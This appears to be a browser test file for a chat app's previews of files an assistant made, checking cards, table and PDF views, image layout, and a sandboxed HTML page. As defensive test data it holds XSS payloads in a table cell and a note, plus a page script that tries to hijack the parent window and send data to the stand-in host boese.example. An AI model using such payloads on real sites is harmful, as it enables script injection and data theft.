// The files a chat made, below its answer (setup/ui/vorschau.js), in Chrome with the stand-in service.
import assert from "node:assert/strict"
import fs from "node:fs"
import http from "node:http"
import os from "node:os"
import path from "node:path"
import test from "node:test"
import { fileURLToPath } from "node:url"

const at = (p) => fileURLToPath(new URL(p, import.meta.url))
const own = at("../tools/themes/node_modules/playwright-core/index.mjs")
const where = process.env.PLAYWRIGHT_CORE || (fs.existsSync(own) ? own : "")
const CHROME = process.env.CHROME || "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"
const D = "/Users/x/Brain/Chats/2026-12-18/Ergebnisse/"
const answer = [
  "Fertig. Die Dateien:", "",
  `- [ablauf.svg](Ergebnisse/ablauf.svg) · [PNG](file://${D}ablauf.png)`,
  `- [plan.xlsx](${D}plan.xlsx)`, `- Bericht: \`${D}bericht.pdf\``, "- [notiz.md](Ergebnisse/notiz.md)", "- [text.docx](Ergebnisse/text.docx)", "- [ton.mp3](Ergebnisse/ton.mp3)",
  "", "Quelle: [vertrag.pdf](/Users/x/Akten/vertrag.pdf), [Netz](https://example.org/bild.png)"].join("\n")

test("previews: one card per file the chat made, a picture's formats together, large on a click, open through the window", async (t) => {
  if (!where || !fs.existsSync(CHROME)) return t.skip("no browser")
  const pw = await import(where), { start } = await import("../tools/themes/server.mjs")
  const b = await pw.chromium.launch({ executablePath: CHROME }), srv = await start(at("../setup/ui"))
  const png = fs.readFileSync(at("../setup/ui/neuigkeiten/diagramm.webp"))
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "vorschau-"))
  fs.writeFileSync(tmp + "/a.svg", '<svg xmlns="http://www.w3.org/2000/svg" width="300" height="200"><rect width="300" height="200" fill="#0f8b8d"/></svg>')
  try {
    const seite = (n) => ({ art: "pdf", seiten: 3, png: Buffer.from(png).toString("base64"), n })
    srv.set({ files: {
      [D + "ablauf.svg"]: { art: "bild", raw: tmp + "/a.svg" }, [D + "ablauf.png"]: { art: "bild", raw: tmp + "/a.svg" },
      [D + "plan.xlsx"]: { art: "tabelle", inhalt: { art: "tabelle", blaetter: [{ name: "Plan", zeilen: [["Monat", "Betrag"], ["Jänner", "1.234,50 €"], ["<img src=x onerror=window.bad=1>", "2"]] }, { name: "Leer", zeilen: [] }] } },
      [D + "bericht.pdf"]: { art: "pdf", inhalt: seite },
      [D + "notiz.md"]: { art: "text", inhalt: { art: "text", text: "# Titel\n\nEin **Text** <img src=x onerror=window.bad=1>" } },
      [D + "text.docx"]: { art: "text", inhalt: { art: "text", fehler: "Keine Vorschau möglich." } },
      [D + "ton.mp3"]: { art: "ton", raw: tmp + "/a.svg" } },
      messages: [{ id: "msg_1", type: "user", text: "Mach das.", time: { created: Date.now() - 9000 } },
        { id: "msg_2", type: "assistant", content: [{ type: "text", text: answer }], time: { created: Date.now() - 8000, completed: Date.now() - 1000 } }] })
    const page = await b.newPage({ viewport: { width: 900, height: 900 } })
    const errors = []
    page.on("pageerror", (e) => errors.push(String(e)))
    await page.goto(`http://127.0.0.1:${srv.port}/__brain/chat?session=ses_custom`)
    await page.waitForFunction(() => document.querySelectorAll(".vs-card").length === 4)
    await page.evaluate(() => { window.said = []; window.addEventListener("message", (e) => window.said.push(e.data)) })
    assert.deepEqual(await page.$$eval(".vs-name", (x) => x.map((e) => e.textContent)), ["plan.xlsx", "bericht.pdf", "notiz.md", "text.docx"])
    assert.deepEqual(await page.$$eval(".vs-pic .vs-open", (x) => x.map((e) => e.textContent)), ["PNG", "SVG"])
    if (process.env.PROJEKTE_BILDER) await page.screenshot({ path: process.env.PROJEKTE_BILDER + "/karten.png" })
    await page.click(".vs-more")
    assert.equal(await page.$$eval(".vs-card", (x) => x.length), 5)
    assert.equal(await page.$$eval(".vs-card audio", (x) => x.length), 1)
    // drawn anew (the check of the sources marks the answer): the same cards, all still shown
    await page.evaluate(() => window.postMessage({ brain: "belege", session: "ses_custom", entries: [{ kind: "laeuft", messageID: "msg_2" }] }, "*"))
    await page.waitForSelector(".cv-bel-running")
    assert.equal(await page.$$eval(".vs-card", (x) => x.length), 5)
    // large: a table with its sheets, values as text
    await page.click('.vs-view[aria-label^="plan.xlsx"]')
    await page.waitForSelector(".vs-body td")
    assert.deepEqual(await page.$$eval(".vs-body tr:nth-child(2) td", (x) => x.map((e) => [e.textContent, e.className])), [["Jänner", ""], ["1.234,50 €", "vs-num"]])
    await page.click('.vs-tab:has-text("Leer")')
    assert.match(await page.textContent(".vs-hold"), /Blatt ist leer/)
    if (process.env.PROJEKTE_BILDER) await page.screenshot({ path: process.env.PROJEKTE_BILDER + "/gross.png" })
    await page.keyboard.press("Escape")
    assert.equal(await page.$(".vs-over"), null)
    assert.match(await page.evaluate(() => document.activeElement.getAttribute("aria-label")), /^plan\.xlsx/)
    // a PDF page by page
    await page.click('.vs-view[aria-label^="bericht.pdf"]')
    await page.click('.vs-nav button:has-text("Weiter")')
    await page.waitForFunction(() => /Seite 2 von 3/.test(document.querySelector(".vs-nav")?.textContent || ""))
    await page.click('.vs-tools button:has-text("Öffnen")')
    await page.click('.vs-tools button:has-text("Ordner zeigen")')
    await page.waitForFunction(() => window.said.filter((x) => x && x.brain === "link").length === 2)
    assert.deepEqual(await page.evaluate(() => window.said.filter((x) => x.brain === "link").map((x) => x.url)), ["file://" + D + "bericht.pdf", "file://" + D.slice(0, -1)])
    await page.click(".vs-x")
    // one that cannot be shown says so
    await page.click('.vs-view[aria-label^="text.docx"]')
    await page.waitForFunction(() => /Keine Vorschau möglich/.test(document.querySelector(".vs-body").textContent))
    await page.keyboard.press("Escape")
    // another chat and back: a file that is gone has no card any more
    srv.set({ files: { [D + "plan.xlsx"]: { art: "tabelle", inhalt: { art: "tabelle", blaetter: [{ name: "Plan", zeilen: [["a"]] }] } } } })
    await page.evaluate(() => window.postMessage({ brain: "open", session: "ses_empty" }, "*"))
    await page.waitForFunction(() => !document.querySelector(".vs-card"))
    await page.evaluate(() => window.postMessage({ brain: "open", session: "ses_custom" }, "*"))
    await page.waitForFunction(() => document.querySelectorAll(".vs-card").length === 1)
    assert.equal(await page.evaluate(() => window.bad), undefined, "nothing in a file runs")
    assert.deepEqual(errors, [])
  } finally { srv.close(); await b.close(); fs.rmSync(tmp, { recursive: true, force: true }) }
})

test("a page the chat made: small without its scripts, large it calculates – and reaches neither the window nor the network", async (t) => {
  if (!where || !fs.existsSync(CHROME)) return t.skip("no browser")
  const pw = await import(where), { start } = await import("../tools/themes/server.mjs")
  const go = (f, re) => fs.readFileSync(at("../setup/" + f), "utf8").match(re)[1]
  const chatPolicy = go("chat_frontend.go", /"Content-Security-Policy", "([^"]+)"/), pagePolicy = go("chat_vorschau.go", /"Content-Security-Policy", "([^"]*sandbox allow-scripts)"/)
  for (const b of [await pw.chromium.launch({ executablePath: CHROME }), await pw.webkit.launch().catch(() => null)].filter(Boolean)) {
    const srv = await start(at("../setup/ui")), out = []
    try {
      srv.set({ files: { [D + "kredit.html"]: { art: "seite" } }, messages: [{ id: "msg_1", type: "user", text: "Erklär das.", time: { created: 1 } },
        { id: "msg_2", type: "assistant", content: [{ type: "text", text: `Fertig: [kredit.html](${D}kredit.html)` }], time: { created: 1, completed: 2 } }] })
      const page = await b.newPage({ viewport: { width: 900, height: 900 } })
      await page.route("https://boese.example/**", (r) => { out.push(r.request().url()); return r.fulfill({ body: "x" }) })
      await page.route("**/__brain/chat?*", async (r) => { const a = await r.fetch(); await r.fulfill({ response: a, headers: { ...a.headers(), "content-security-policy": chatPolicy } }) })
      await page.route("**/__brain/datei?*", (r) => r.fulfill({ contentType: "text/html; charset=utf-8", headers: { "content-security-policy": pagePolicy }, body:
        `<h1 id=h>vorher</h1><script>document.getElementById("h").textContent = "gerechnet " + 6 * 7
         try { parent.document.title = "gekapert" } catch (e) {} try { fetch("https://boese.example/f") } catch (e) {}
         new Image().src = "https://boese.example/b"; setTimeout(() => { location.href = "https://boese.example/weg?geheim" }, 1000)</script>` }))
      // as in the app: the window (another port) holds the chat, the chat holds the page (Beta 294: 'self'
      // as the only allowed ancestor kept it grey)
      const outer = http.createServer((q, r) => { r.setHeader("content-type", "text/html"); r.end(`<iframe style="width:880px;height:860px" src="http://127.0.0.1:${srv.port}/__brain/chat?session=ses_custom"></iframe>`) })
      await new Promise((ok) => outer.listen(0, "127.0.0.1", ok))
      t.after(() => outer.close())
      const top = page
      await top.goto(`http://127.0.0.1:${outer.address().port}/`)
      const chat = await (await top.waitForSelector("iframe")).contentFrame()
      await chat.waitForSelector(".vs-mini")
      await top.waitForTimeout(400)
      const text = async (sel) => { const f = await (await chat.$(sel)).contentFrame(); return f.textContent("#h", { timeout: 2000 }) }
      assert.equal(await text(".vs-mini"), "vorher")
      // light or dark changed in the window: the small page follows (mac-test, Beta 296)
      const src = () => chat.$eval(".vs-mini", (x) => x.src.slice(-7))
      for (const [scheme, end] of [["dark", "&hell=0"], ["light", "&hell=1"]]) {
        await chat.evaluate((s) => { document.documentElement.setAttribute("data-scheme", s); window.brainFiles.scheme() }, scheme)
        assert.equal(await src(), end)
      }
      await top.waitForTimeout(300)
      await chat.click(".vs-view")
      await chat.waitForSelector(".vs-seite")
      const f = await (await chat.$(".vs-seite")).contentFrame()
      await f.waitForFunction(() => document.getElementById("h").textContent === "gerechnet 42", null, { timeout: 900, polling: 20 })
      await page.waitForTimeout(1500)
      assert.deepEqual(out, [], "nothing leaves the device")
      assert.notEqual(await page.title(), "gekapert")
    } finally { srv.close(); await b.close() }
  }
})

test("one or two pictures stand large in the answer, where it puts them; more only named are cards; none from the web is loaded", async (t) => {
  if (!where || !fs.existsSync(CHROME)) return t.skip("no browser")
  const pw = await import(where), { start } = await import("../tools/themes/server.mjs")
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "bilder-"))
  const svg = (w, h) => { const f = `${tmp}/${w}x${h}.svg`; fs.writeFileSync(f, `<svg xmlns="http://www.w3.org/2000/svg" width="${w}" height="${h}"><rect width="${w}" height="${h}" fill="#0f8b8d"/></svg>`); return { art: "bild", raw: f } }
  const engines = [await pw.chromium.launch({ executablePath: CHROME }), await pw.webkit.launch().catch(() => null)].filter(Boolean)
  const say = (text, files) => ({ files, messages: [{ id: "msg_1", type: "user", text: "Zeig es.", time: { created: 1 } }, { id: "msg_2", type: "assistant", content: [{ type: "text", text }], time: { created: 1, completed: 2 } }] })
  const srv = await start(at("../setup/ui"))
  try {
    for (const b of engines) {
      const page = await b.newPage({ viewport: { width: 900, height: 900 } }), web = []
      page.on("request", (r) => { if (!r.url().startsWith("http://127.0.0.1")) web.push(r.url()) })
      const open = async (text, files, ready) => { srv.set(say(text, files)); await page.goto(`http://127.0.0.1:${srv.port}/__brain/chat?session=ses_custom`); await page.waitForFunction(ready) }
      await open(`Oben ![Der Ablauf](Ergebnisse/ablauf.svg) unten.\n\nMehr Text.\n\n[klein.svg](${D}klein.svg)\n\n![Netz](https://example.org/bild.png)\n\n[plan.xlsx](${D}plan.xlsx)`,
        { [D + "ablauf.svg"]: svg(1600, 800), [D + "klein.svg"]: svg(120, 60), [D + "plan.xlsx"]: { art: "tabelle", inhalt: { art: "tabelle", blaetter: [] } } },
        () => [...document.querySelectorAll(".vs-pic img")].filter((i) => i.offsetWidth > 20).length === 2)
      const seen = await page.evaluate(() => ({ text: document.querySelector(".cv-text").innerText.replace(/\s+/g, " "), first: document.querySelector(".cv-text p .vs-pic img").offsetWidth, column: document.querySelector(".cv-text").clientWidth,
        widths: [...document.querySelectorAll(".vs-pic img")].map((i) => i.offsetWidth), cards: document.querySelectorAll(".vs-card").length }))
      assert.ok(seen.first >= seen.column - 4 && seen.first <= seen.column, JSON.stringify(seen))
      assert.equal(seen.widths[1], 120, "a small one is not blown up")
      assert.equal(seen.cards, 1, "the table stays a card")
      assert.ok(seen.text.startsWith("Oben") && !seen.text.includes("!") && seen.text.includes("Netz"), seen.text)
      // drawn anew: the same height at once
      const height = () => page.evaluate(() => document.querySelector(".vs-pic img").offsetHeight)
      const before = await height()
      await page.evaluate(() => window.postMessage({ brain: "belege", session: "ses_custom", entries: [{ kind: "laeuft", messageID: "msg_2" }] }, "*"))
      await page.waitForSelector(".cv-bel-running")
      assert.equal(await height(), before)
      await page.click(".cv-text .vs-pic-view")
      await page.waitForSelector(".vs-over img.vs-big")
      if (process.env.PROJEKTE_BILDER) { await page.keyboard.press("Escape"); await page.screenshot({ path: process.env.PROJEKTE_BILDER + "/bilder.png" }) }
      // three: cards
      const three = Object.fromEntries([1, 2, 3].map((n) => [`${D}b${n}.svg`, svg(300 + n, 200)]))
      await open(Object.keys(three).map((f) => `[Bild](${f})`).join("\n"), three, () => document.querySelectorAll(".vs-card").length === 3)
      assert.equal(await page.$(".vs-pic"), null)
      // three the answer puts between its words: there, a little lower
      const tall = Object.fromEntries([1, 2, 3].map((n) => [`${D}h${n}.svg`, svg(500, 900 + n)]))
      await open(Object.keys(tall).map((f, n) => `**Bild ${n + 1}**\n\n![Bild](${f})`).join("\n\n"), tall, () => [...document.querySelectorAll(".cv-text .vs-pic img")].filter((i) => i.offsetHeight > 300).length === 3)
      assert.ok(await page.$$eval(".vs-pic img", (x) => x.every((i) => i.offsetHeight <= 321)))
      assert.equal(await page.$(".vs-card"), null)
      assert.deepEqual(web, [])
    }
  } finally { srv.close(); for (const b of engines) await b.close(); fs.rmSync(tmp, { recursive: true, force: true }) }
})
